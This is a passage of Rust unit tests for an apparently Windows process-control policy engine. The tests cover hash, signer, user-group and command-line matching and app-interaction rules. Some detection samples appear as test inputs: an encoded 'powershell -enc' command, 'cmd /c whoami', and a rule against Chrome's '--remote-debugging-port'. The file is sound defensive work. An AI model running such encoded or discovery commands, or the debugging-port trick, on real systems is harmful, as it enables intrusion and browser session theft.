            ..ImageMatch::default()
        },
    );
    let p = ChildProcessPolicy::compile(&no_library(vec![by_hash, by_signer])).unwrap();
    let decide = |child: ImageFacts| {
        p.evaluate(&LaunchRequest {
            parent: img(r"C:\Windows\explorer.exe"),
            child,
            ..LaunchRequest::default()
        })
    };

    let mut f = img(r"C:\Tools\x.exe");
    assert!(!decide(f.clone()).blocks(), "unknown facts never match");
    f.sha256 = Some("ab".repeat(32));
    assert_eq!(decide(f.clone()).rule_id.as_deref(), Some("deny-hash"));
    f.sha256 = Some("cd".repeat(32));
    assert!(!decide(f.clone()).blocks());

    f.publisher = Some("O=Example Corp, C=AU".to_owned());
    assert!(!decide(f.clone()).blocks(), "product unknown");
    f.product = Some("remote desktop".to_owned());
    assert_eq!(
        decide(f.clone()).rule_id.as_deref(),
        Some("deny-signed-tool")
    );
    f.product = Some("Updater".to_owned());
    assert!(!decide(f.clone()).blocks());
    f.publisher = Some("O=Other".to_owned());
    f.product = Some("Remote".to_owned());
    assert!(!decide(f).blocks());
}

#[test]
fn user_match_by_sid_and_group() {
    let mut e = entry("deny-for-user", EntryAction::Deny, &["x.exe"]);
    e.user_match = Some(UserMatch {
        sids: vec!["S-1-5-21-1-2-3-1001".to_owned()],
        groups: vec!["S-1-5-32-545".to_owned()],
        elevated: Some(false),
        ..UserMatch::default()
    });
    let p = ChildProcessPolicy::compile(&no_library(vec![e])).unwrap();
    let mut req = launch(r"C:\Windows\explorer.exe", r"C:\x.exe", "x");
    req.user = UserContext {
        sid: Some("s-1-5-21-1-2-3-1001".to_owned()),
        groups: Some(vec!["S-1-1-0".to_owned(), "S-1-5-32-545".to_owned()]),
        is_elevated: Some(false),
        ..UserContext::default()
    };
    assert!(p.evaluate(&req).blocks());

    let mut other_sid = req.clone();
    other_sid.user.sid = Some("S-1-5-21-1-2-3-1002".to_owned());
    assert!(!p.evaluate(&other_sid).blocks());
    let mut no_group = req.clone();
    no_group.user.groups = Some(vec!["S-1-1-0".to_owned()]);
    assert!(!p.evaluate(&no_group).blocks());
    let mut unknown = req.clone();
    unknown.user.sid = None;
    unknown.user.groups = None;
    assert!(!p.evaluate(&unknown).blocks());
    req.user.is_elevated = Some(true);
    assert!(!p.evaluate(&req).blocks());

    // A user match with only `elevated` is not empty.
    assert!(
        !UserMatch {
            elevated: Some(true),
            ..UserMatch::default()
        }
        .is_empty()
    );
}

fn cmdline_policy(m: CmdlineMatch) -> ChildProcessPolicy {
    let mut e = entry("deny", EntryAction::Deny, &["*"]);
    e.cmdline_match = Some(m);
    ChildProcessPolicy::compile(&no_library(vec![e])).unwrap()
}

fn blocks_line(p: &ChildProcessPolicy, child: &str, line: &str) -> bool {
    p.evaluate(&launch(r"C:\Windows\explorer.exe", child, line))
        .blocks()
}

#[test]
fn cmdline_case_sensitive_contains_and_decoded_payload() {
    let tool = r"C:\Tools\tool.exe";
    let p = cmdline_policy(CmdlineMatch {
        contains: vec!["Write-Host".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    assert!(blocks_line(&p, tool, "tool Write-Host"));
    assert!(!blocks_line(&p, tool, "tool write-host"));
    // "Write-Host Hello", UTF-16LE base64: found in the decoded payload.
    let enc = "powershell -enc VwByAGkAdABlAC0ASABvAHMAdAAgAEgAZQBsAGwAbwA=";
    assert!(blocks_line(&p, PS, enc));
    let lower = cmdline_policy(CmdlineMatch {
        contains: vec!["write-host".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    assert!(!blocks_line(&lower, PS, enc));
}

#[test]
fn cmdline_not_contains() {
    let p = cmdline_policy(CmdlineMatch {
        not_contains: vec!["--safe-mode".to_owned()],
        ..CmdlineMatch::default()
    });
    let tool = r"C:\Tools\tool.exe";
    assert!(blocks_line(&p, tool, "tool --run"));
    assert!(!blocks_line(&p, tool, "tool --run --SAFE-MODE"));
}

#[test]
fn cmdline_args_in_order_case_sensitive() {
    let p = cmdline_policy(CmdlineMatch {
        args_in_order: vec!["/Run".to_owned(), "Fo?bar*".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    let tool = r"C:\Tools\tool.exe";
    assert!(blocks_line(&p, tool, "tool -Run x Foobar.txt"));
    assert!(
        !blocks_line(&p, tool, "tool -run x Foobar.txt"),
        "switch case"
    );
    assert!(
        !blocks_line(&p, tool, "tool -Run x foobar.txt"),
        "literal case"
    );
    assert!(!blocks_line(&p, tool, "tool Foobar.txt -Run"), "order");
}

#[test]
fn present_switch_skips_bare_dashes() {
    let p = cmdline_policy(CmdlineMatch {
        present: vec!["f".to_owned()],
        ..CmdlineMatch::default()
    });
    let tool = r"C:\Tools\tool.exe";
    assert!(!blocks_line(&p, tool, "tool - out"));
    assert!(blocks_line(&p, tool, "tool - -f out"));
}

#[test]
fn cmdline_runs_none_of_alone() {
    let m = CmdlineMatch {
        runs_none_of: vec!["*.bat".to_owned()],
        ..CmdlineMatch::default()
    };
    assert!(!m.is_empty());
    // Named `cmd.exe`: a `*` child would also match the segment itself.
    let mut e = entry("deny-cmd-unless-batch", EntryAction::Deny, &["cmd.exe"]);
    e.cmdline_match = Some(m);
    let p = ChildProcessPolicy::compile(&no_library(vec![e])).unwrap();
    assert!(blocks_line(&p, CMD, "cmd /c whoami"));
    assert!(!blocks_line(&p, CMD, "cmd /c build.bat"));
    let absent_only = CmdlineMatch {
        absent: vec!["x".to_owned()],
        ..CmdlineMatch::default()
    };
    assert!(!absent_only.is_empty());
}

#[test]
fn app_interaction_target_command_line_and_default_deny() {
    let mut e = ControlEntry::new(
        "allow-browser-without-debugging",
        EntryAction::Allow,
        ImageMatch::names(["chrome.exe"]),
    );
    e.cmdline_match = Some(CmdlineMatch {
        not_contains: vec!["--remote-debugging-port".to_owned()],
        ..CmdlineMatch::default()
    });
    e.message = Some("ok".to_owned());
    let p = AppInteractionPolicy::compile(&AppInteractionSection {
        default: ListMode::DenyAllExcept,
        entries: vec![e],
    })
    .unwrap();
    let req = |line: Option<&str>| InteractionRequest {
        op: InteractionOp::SendInput,
        source: img(WORD),
        source_ancestors: Vec::new(),
        target: img(BROWSER),
        target_command_line: line.map(str::to_owned),
        user: UserContext::default(),
    };
    let ok = p.evaluate(&req(Some("chrome.exe --profile-directory=Default")));
    assert_eq!(ok.action, EntryAction::Allow);
    assert_eq!(
        ok.rule_id.as_deref(),
        Some("allow-browser-without-debugging")
    );
    assert_eq!(ok.message.as_deref(), Some("ok"));

    for line in [Some("chrome.exe --remote-debugging-port=9222"), None] {
        let d = p.evaluate(&req(line));
        assert!(d.blocks(), "{line:?}");
        assert_eq!(d.rule_id.as_deref(), Some("default"));
        assert_eq!(d.source, RuleSource::Default);
    }
}

#[test]
fn lint_broad_allow_any_parent_and_app_interaction_deny_all() {
    let w = lint_child_process(&ChildProcessSection {
        entries: vec![entry("allow-all", EntryAction::Allow, &["*"])],
        library: LibrarySelection {
            rules: BTreeMap::from([("office_to_script_hosts".to_owned(), RuleState::Audit)]),
            ..LibrarySelection::default()
        },
        ..ChildProcessSection::default()
    });
    assert_eq!(codes(&w), [LintCode::BroadAllowAnyParent]);
    assert_eq!(w[0].entry.as_deref(), Some("allow-all"));

    let w = lint_app_interaction(&AppInteractionSection {
        default: ListMode::DenyAllExcept,
        entries: vec![entry("deny-cmd", EntryAction::Deny, &["cmd.exe"])],
    });
    assert_eq!(codes(&w), [LintCode::DenyAllWithoutAllows]);
    assert_eq!(w[0].section, "app_interaction");
}
